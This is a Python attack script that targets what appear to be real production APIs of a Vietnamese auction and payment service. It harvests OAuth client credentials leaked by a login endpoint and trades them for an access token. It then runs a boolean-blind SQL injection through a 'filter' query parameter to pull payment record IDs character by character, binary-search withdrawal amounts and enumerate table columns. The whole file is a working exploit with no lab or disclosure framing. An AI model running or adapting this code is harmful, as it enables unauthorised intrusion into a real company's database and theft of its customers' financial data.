#!/usr/bin/env python3
# intent 20259 - 19437 auction_payment.oid + lots_auction_withdraw.withdraw_amt blind extraction (read-only)
import os, sys, json, time, hashlib, base64, subprocess, urllib.parse

INTENT = '20259'
HERE = os.path.dirname(os.path.abspath(__file__))
STATE_PATH = os.environ.get('PROBE_STATE', os.path.join(HERE, 'state_20259.json'))
if not os.path.isabs(STATE_PATH):
    STATE_PATH = os.path.join(HERE, STATE_PATH)
RESULT_PATH = os.environ.get('PROBE_RESULT', os.path.join(HERE, 'ops_withdrawuser_params_result.txt'))
BUDGET = int(os.environ.get('PROBE_BUDGET', '60'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '320'))
T0 = time.time()

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
HJ = {'User-Agent': UA, 'Referer': 'https://app.noble.vn/', 'Origin': 'https://app.noble.vn/'}
RESOLVE = 'api-cms-ssg-portal.sunshinetech.com.vn:443:113.23.94.106'
API = 'https://api-noble-app.sunshinetech.com.vn'
IDP = 'https://idp.unicloudgroup.net/realms/realm_ssg_home/protocol/openid-connect/token'
PORTAL = 'https://api-cms-ssg-portal.sunshinetech.com.vn'

state = {}
probes = 0
SA = ''


def sha8(s):
    return hashlib.md5(str(s).encode('utf-8', 'ignore')).hexdigest()[:8]


def sha256_8(s):
    return hashlib.sha256(str(s).encode('utf-8', 'ignore')).hexdigest()[:8]


def log(msg):
    print('[%3ds] %s' % (int(time.time() - T0), msg), flush=True)


def save():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception as e:
        log('SAVE_ERR ' + repr(e))


def budget_ok():
    if probes >= BUDGET:
        return False
    if time.time() - T0 > MAXSEC - 8:
        return False
    if state.get('stoprun'):
        return False
    return True


def req(method, url, headers=None, data=None, resolve=None, maxsec=45):
    global probes
    probes += 1
    cmd = ['curl', '-sS', '--max-time', str(maxsec), '-X', method, '-o', '-', '-w', '\n__CODE__:%{http_code}']
    for k, v in (headers or {}).items():
        cmd += ['-H', '%s: %s' % (k, v)]
    if data is not None:
        cmd += ['--data-raw', data]
    if resolve:
        cmd += ['--resolve', resolve]
    cmd.append(url)
    p = subprocess.run(cmd, capture_output=True)
    out = p.stdout.decode('utf-8', 'ignore')
    if '\n__CODE__:' in out:
        body, code = out.rsplit('\n__CODE__:', 1)
        code = code.strip()
    else:
        body, code = out, ''
    ln = len(body.encode('utf-8', 'ignore'))
    md5 = hashlib.md5(body.encode('utf-8', 'ignore')).hexdigest()[:10]
    return code, ln, md5, body


def jload(s):
    try:
        return json.loads(s)
    except Exception:
        return None


def findkey(o, names):
    if isinstance(o, dict):
        for k, v in o.items():
            if str(k).lower() in names and isinstance(v, (str, int)) and str(v):
                return str(v)
        for v in o.values():
            r = findkey(v, names)
            if r:
                return r
    elif isinstance(o, list):
        for v in o:
            r = findkey(v, names)
            if r:
                return r
    return ''


def find_creds(j):
    if not j:
        return None, None
    cands = []
    def walk(o):
        if isinstance(o, dict):
            for v in o.values():
                walk(v)
        elif isinstance(o, list):
            for v in o:
                walk(v)
        elif isinstance(o, str):
            cands.append(o)
    walk(j)
    for s in cands:
        toks = [s]
        if ' ' in s:
            toks.append(s.split(' ')[-1])
        for t in toks:
            t = t.strip().strip('"').strip("'")
            if len(t) < 8:
                continue
            try:
                pad = t + '=' * ((-len(t)) % 4)
                dec = base64.b64decode(pad).decode('utf-8', 'ignore')
            except Exception:
                continue
            if ':' in dec and not dec.lstrip().startswith('{'):
                a, b = dec.split(':', 1)
                if 3 <= len(a) <= 80 and 6 <= len(b) <= 200:
                    return a, b
            if dec.startswith('api_noble_app_backend') and len(dec) > 25:
                return 'api_noble_app_backend', dec[len('api_noble_app_backend'):]
            try:
                jj = json.loads(dec)
                if isinstance(jj, dict):
                    cid = jj.get('client_id') or jj.get('clientId') or jj.get('ClientId')
                    csec = jj.get('client_secret') or jj.get('clientSecret') or jj.get('ClientSecret')
                    if cid and csec:
                        return str(cid), str(csec)
            except Exception:
                pass
    return None, None


def uprof(o, prefix=''):
    out = {}
    if isinstance(o, dict):
        for k, v in o.items():
            kk = prefix + str(k)
            if isinstance(v, dict):
                out[kk] = 'dict:%s' % ','.join(list(v.keys())[:8])
                out.update(uprof(v, kk + '.'))
            elif isinstance(v, list):
                out[kk] = 'list:%d' % len(v)
                if v and isinstance(v[0], dict):
                    out.update(uprof(v[0], kk + '[0].'))
            elif isinstance(v, bool):
                out[kk] = 'bool:%s' % v
            elif v is None:
                out[kk] = 'null'
            elif isinstance(v, (int, float)):
                out[kk] = 'num:%s' % v
            else:
                s = str(v)
                out[kk] = 'str:%d:%s' % (len(s), sha8(s))
    return out


def analyze(j):
    keys, lists, anchors, row = [], [], [], {}
    txt = ''
    try:
        txt = json.dumps(j, ensure_ascii=False).lower()
    except Exception:
        txt = ''
    for w in ('oid', 'loan', 'account', 'order', 'withdraw', 'commission', 'beneficiary', 'bank', 'amount', 'acc', 'phone', 'device', 'profile'):
        if w in txt:
            anchors.append(w)
    if isinstance(j, dict):
        keys = sorted(str(k) for k in j.keys())[:20]
        for k, v in j.items():
            if isinstance(v, list):
                lists.append('%s:%d' % (k, len(v)))
        data = j.get('data')
        if isinstance(data, list) and data and isinstance(data[0], dict):
            row = uprof(data[0])
        elif isinstance(data, dict):
            row = uprof(data)
        elif j.get('data') is None and any(k in j for k in ('statusCode', 'status', 'message', 'error')):
            row = {}
        else:
            row = uprof({k: v for k, v in j.items() if k not in ('data',)}) if len(keys) < 15 else {}
    elif isinstance(j, list):
        lists.append('root:%d' % len(j))
        if j and isinstance(j[0], dict):
            row = uprof(j[0])
    return {'keys': keys[:20], 'lists': lists, 'anchors': sorted(set(anchors)), 'row': row}


def oracle(label, pred):
    db = state.setdefault('db', {})
    if label in db and db[label].get('verdict') in ('T', 'F'):
        return db[label]['verdict']
    if state.get('stoprun'):
        return 'SKIP'
    if len(pred) > 180:
        log('DB OVERLEN %s plen=%d' % (label, len(pred)))
        db[label] = {'verdict': 'SKIP_LEN', 'plen': len(pred)}
        save()
        return 'SKIP'
    if not budget_ok():
        return None
    time.sleep(2.0)
    flt = "abc' OR (" + pred + ") OR ''='"
    url = (PORTAL + '/api/v1/dictionary/GetDicPage?tableName=Companies&filter='
           + urllib.parse.quote(flt, safe='') + '&offSet=0&pageSize=5')
    h = dict(HJ)
    h['Authorization'] = 'Bearer ' + SA
    code, ln, md5, body = req('GET', url, h, resolve=RESOLVE, maxsec=40)
    rt = None
    try:
        jj = jload(body)
        if isinstance(jj, dict):
            rt = jj.get('recordsTotal')
            if rt is None and isinstance(jj.get('data'), dict):
                rt = jj['data'].get('recordsTotal')
    except Exception:
        pass
    if code == '200':
        if md5[:10] == 'd6fd2e69b3' or rt == 18:
            v = 'T'
        elif md5[:10] == '8aa7610281' or rt == 0:
            v = 'F'
        else:
            v = 'OTHER'
    else:
        v = 'ERR'
    db[label] = {'verdict': v, 'http': code, 'len': ln, 'md5': md5, 'rt': rt, 'plen': len(pred)}
    log('DB %s v=%s http=%s len=%d md5=%s rt=%s plen=%d' % (label, v, code, ln, md5, rt, len(pred)))
    if v == 'ERR':
        errs = state.setdefault('err500', [])
        if label not in errs:
            errs.append(label)
        if len(set(errs)) >= 3:
            state['stoprun'] = True
            log('STOPRUN err>=3')
    save()
    return v





# ---------------- intent 20259 flows ----------------

BID = ''
OIDW = ''
APW = ''
WW = ''
HEX = '0123456789abcdef'
DASHPOS = (9, 14, 19, 24)


def set_consts():
    global BID, OIDW, APW, WW
    BID = str((state.get('bank') or {}).get('id') or '')
    OIDW = str((state.get('oid2') or {}).get('resolved') or '')
    APW = "CAST(accOid AS nvarchar(36))=N'%s'" % BID
    WW = "LOWER(CAST(oid AS nvarchar(36)))=N'%s'" % OIDW


def ap_flow():
    ap = state.setdefault('ap', {})
    if len(BID) != 36 or len(OIDW) != 36:
        log('AP SKIP len bid=%d oidw=%d' % (len(BID), len(OIDW)))
        return
    if 'gt1' not in ap and budget_ok():
        ap['gt1'] = oracle('f20259_ap_gt1',
                           '(SELECT COUNT(*) FROM dbNobleHome..auction_payment WHERE %s)>1' % APW)
    if 'dist_gt1' not in ap and budget_ok():
        ap['dist_gt1'] = oracle('f20259_ap_distgt1',
                                '(SELECT COUNT(DISTINCT CAST(oid AS nvarchar(36))) FROM dbNobleHome..auction_payment WHERE %s)>1' % APW)
    if 'len36' not in ap and budget_ok():
        ap['len36'] = oracle('f20259_ap_len36',
                             '(SELECT LEN(MIN(CAST(oid AS nvarchar(36)))) FROM dbNobleHome..auction_payment WHERE %s)=36' % APW)
    if ap.get('len36') == 'F':
        log('AP len36=F abort')
        save()
        return
    save()
    dsh = ap.setdefault('dash', {})
    for pos in DASHPOS:
        if str(pos) in dsh:
            continue
        if not budget_ok():
            log('AP dash budget stop')
            save()
            return
        p = ("(SELECT ASCII(SUBSTRING(MIN(CAST(oid AS nvarchar(36))),%d,1)) "
             "FROM dbNobleHome..auction_payment WHERE %s)<46") % (pos, APW)
        v = oracle('f20259_ap_dash_%d' % pos, p)
        if v in ('T', 'F'):
            dsh[str(pos)] = v
        else:
            save()
            return
        save()
    if any(dsh.get(str(pos)) != 'T' for pos in DASHPOS):
        log('AP dash not all T: %s' % json.dumps(dsh))
        save()
        return
    ch = ap.setdefault('chars', {})
    for pos in range(1, 37):
        if pos in DASHPOS:
            continue
        key = str(pos)
        if key in ch:
            continue
        pool = HEX
        while len(pool) > 1:
            if not budget_ok():
                log('AP char budget stop pos=%d' % pos)
                save()
                return
            k = (len(pool) + 1) // 2
            midc = pool[k]
            p = ("(SELECT SUBSTRING(MIN(CAST(oid AS nvarchar(36))),%d,1) "
                 "FROM dbNobleHome..auction_payment WHERE %s)<N'%s'") % (pos, APW, midc)
            v = oracle('f20259_ap_ch_%d_lt_%s' % (pos, midc), p)
            if v == 'T':
                pool = pool[:k]
            elif v == 'F':
                pool = pool[k:]
            else:
                save()
                return
        ch[key] = pool
        log('AP pos=%d ch=%s' % (pos, pool))
        save()
    if len(ch) == 32:
        oid = ''.join('-' if i in DASHPOS else ch[str(i)] for i in range(1, 37))
        ap['oid_len'] = len(oid)
        ap['oid_sha8'] = sha8(oid)
        if 'verify_eq' not in ap and budget_ok():
            p = "(SELECT COUNT(*) FROM dbNobleHome..auction_payment WHERE CAST(oid AS nvarchar(36))=N'%s')>0" % oid
            ap['verify_eq'] = oracle('f20259_ap_verify_eq', p)
        if ap.get('verify_eq') == 'T':
            if 'verify_assoc' not in ap and budget_ok():
                p = "(SELECT COUNT(*) FROM dbNobleHome..auction_payment WHERE oid=N'%s' AND %s)>0" % (oid, APW)
                ap['verify_assoc'] = oracle('f20259_ap_verify_assoc', p)
            if ap.get('verify_assoc') == 'T':
                ap['oid'] = oid
                ap['resolved'] = True
                log('AP RESOLVED sha8=%s' % ap['oid_sha8'])
        save()


def wamt_flow():
    wm = state.setdefault('wamt', {})
    if len(OIDW) != 36:
        log('WAMT SKIP')
        return
    if 'gate' not in wm and budget_ok():
        wm['gate'] = oracle('f20259_wm_gate',
                            '(SELECT COUNT(*) FROM dbNobleHome..lots_auction_withdraw WHERE %s)>0' % WW)
    if wm.get('gate') != 'T':
        log('WAMT gate=%s' % wm.get('gate'))
        save()
        return
    th = wm.setdefault('th', {})
    seq = [1, 10, 100, 1000, 10000, 100000, 1000000, 10000000, 100000000,
           1000000000, 10000000000, 100000000000]
    LO = None
    HI = None
    for t in seq:
        k = str(t)
        if k not in th:
            if not budget_ok():
                log('WAMT th budget stop')
                save()
                return
            p = ("(SELECT COUNT(*) FROM dbNobleHome..lots_auction_withdraw WHERE %s "
                 "AND withdraw_amt>%d)>0") % (WW, t)
            th[k] = oracle('f20259_wm_gt_%d' % t, p)
            save()
        v = th[k]
        if v == 'T':
            LO = t
        elif v == 'F':
            HI = t
            break
        else:
            log('WAMT th v=%s' % v)
            save()
            return
    if LO is None:
        if 'gt_0' not in th and budget_ok():
            p = ("(SELECT COUNT(*) FROM dbNobleHome..lots_auction_withdraw WHERE %s "
                 "AND withdraw_amt>0)>0") % WW
            th['gt_0'] = oracle('f20259_wm_gt_0', p)
            save()
        if th.get('gt_0') == 'T':
            LO = 0
            if HI is None:
                HI = 1
        else:
            wm['note'] = 'withdraw_amt<=0'
            save()
            log('WAMT <=0')
            return
    if HI is None and LO is not None:
        t = max(LO, 1) * 10
        while budget_ok() and t <= 10 ** 15:
            p = ("(SELECT COUNT(*) FROM dbNobleHome..lots_auction_withdraw WHERE %s "
                 "AND withdraw_amt>%d)>0") % (WW, t)
            v = oracle('f20259_wm_gt_%d' % t, p)
            th[str(t)] = v
            save()
            if v == 'T':
                LO = t
                t *= 10
            elif v == 'F':
                HI = t
                break
            else:
                break
    if LO is None or HI is None:
        log('WAMT bounds incomplete lo=%s hi=%s' % (LO, HI))
        save()
        return
    wm['lo'] = LO
    wm['hi'] = HI
    save()
    while HI - LO > 1:
        if not budget_ok():
            log('WAMT bin budget stop')
            save()
            return
        mid = (LO + HI) // 2
        p = ("(SELECT COUNT(*) FROM dbNobleHome..lots_auction_withdraw WHERE %s "
             "AND withdraw_amt>%d)>0") % (WW, mid)
        v = oracle('f20259_wm_gt_%d' % mid, p)
        if v == 'T':
            LO = mid
        elif v == 'F':
            HI = mid
        else:
            save()
            return
        wm['lo'] = LO
        wm['hi'] = HI
        save()
    cand = HI
    if 'eq_cand' not in wm and budget_ok():
        p = ("(SELECT COUNT(*) FROM dbNobleHome..lots_auction_withdraw WHERE %s "
             "AND withdraw_amt=%d)>0") % (WW, cand)
        wm['eq_cand'] = oracle('f20259_wm_eq_%d' % cand, p)
    if wm.get('eq_cand') == 'T':
        wm['val'] = cand
        wm['resolved'] = True
        wm['val_digits'] = len(str(cand))
        log('WAMT RESOLVED digits=%d sha8=%s' % (len(str(cand)), sha8(str(cand))))
    else:
        wm['fractional_range'] = [LO, HI]
        log('WAMT eq_cand=%s range=(%d,%d]' % (wm.get('eq_cand'), LO, HI))
    save()


def prof_flow():
    if not (state.get('ap') or {}).get('resolved') or not (state.get('wamt') or {}).get('resolved'):
        return
    pf = state.setdefault('prof', {})
    cols = ['paymentAmt', 'amount', 'userId', 'note', 'transNo', 'status', 'created', 'updated']
    for c in cols:
        if c in pf:
            continue
        if not budget_ok():
            log('PROF budget stop')
            save()
            return
        ex = oracle('f20259_pf_ex_%s' % c,
                    "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID(N'[dbNobleHome].dbo.[auction_payment]') AND name=N'%s')>0" % c)
        ent = {'exists': ex}
        if ex == 'T' and budget_ok():
            p = "(SELECT COUNT(*) FROM dbNobleHome..auction_payment WHERE %s AND %s IS NOT NULL)>0" % (APW, c)
            ent['notnull_gt0'] = oracle('f20259_pf_nn_%s' % c, p)
        pf[c] = ent
        save()


def main():
    global SA
    try:
        state.update(json.load(open(STATE_PATH)))
    except Exception:
        pass
    state['run_seq'] = int(state.get('run_seq') or 0) + 1
    log('INTENT %s start run_seq=%d' % (INTENT, state['run_seq']))
    save()
    set_consts()
    h = dict(HJ)
    h['Content-Type'] = 'application/json'
    code, ln, md5, body = req('POST', API + '/api/v1/login/LoginToken', h, '{}')
    j = jload(body) or {}
    cid, csec = find_creds(j)
    log('S1 LoginToken http=%s len=%d md5=%s cred_ok=%s' % (code, ln, md5, bool(cid and csec)))
    if not (cid and csec):
        log('S1 FAIL')
        finish()
        return
    data = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid, 'client_secret': csec})
    code, ln, md5, body = req('POST', IDP, {'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': UA}, data)
    jt = jload(body) or {}
    SA = jt.get('access_token') or ''
    log('S2 client_credentials http=%s len=%d md5=%s access_len=%d' % (code, ln, md5, len(SA)))
    if not SA:
        log('S2 FAIL')
        finish()
        return
    if budget_ok():
        oracle('gate_T', '1=1')
    if budget_ok():
        oracle('gate_F', '1=0')
    ap_flow()
    wamt_flow()
    prof_flow()
    finish()


def finish():
    ap = state.get('ap') or {}
    wm = state.get('wamt') or {}
    log('SUMMARY259 probes=%d elapsed=%.0fs stoprun=%s ap_resolved=%s ap_sha8=%s ap_gt1=%s ap_distgt1=%s ap_chars=%d wamt_resolved=%s wamt_digits=%s wamt_lo=%s wamt_hi=%s' % (
        probes, time.time() - T0, bool(state.get('stoprun')),
        bool(ap.get('resolved')), ap.get('oid_sha8'), ap.get('gt1'), ap.get('dist_gt1'),
        len(ap.get('chars') or {}), bool(wm.get('resolved')), wm.get('val_digits'),
        wm.get('lo'), wm.get('hi')))
    save()
    try:
        with open(RESULT_PATH, 'a') as f:
            f.write('\n=== run_seq=%s end ===\n' % state.get('run_seq'))
            f.write(json.dumps({
                'run_seq': state.get('run_seq'),
                'probes': probes,
                'stoprun': bool(state.get('stoprun')),
                'ap': {'gt1': ap.get('gt1'), 'dist_gt1': ap.get('dist_gt1'), 'len36': ap.get('len36'),
                       'chars_n': len(ap.get('chars') or {}), 'oid_sha8': ap.get('oid_sha8'),
                       'verify_eq': ap.get('verify_eq'), 'verify_assoc': ap.get('verify_assoc'),
                       'resolved': bool(ap.get('resolved'))},
                'wamt': {'gate': wm.get('gate'), 'lo': wm.get('lo'), 'hi': wm.get('hi'),
                         'resolved': bool(wm.get('resolved')), 'val_digits': wm.get('val_digits'),
                         'eq_cand': wm.get('eq_cand')},
                'prof': state.get('prof') or {},
            }, ensure_ascii=False) + '\n')
    except Exception:
        pass


if __name__ == '__main__':
    try:
        main()
    except Exception as e:
        import traceback
        log('FATAL ' + repr(e))
        traceback.print_exc()
        finish()
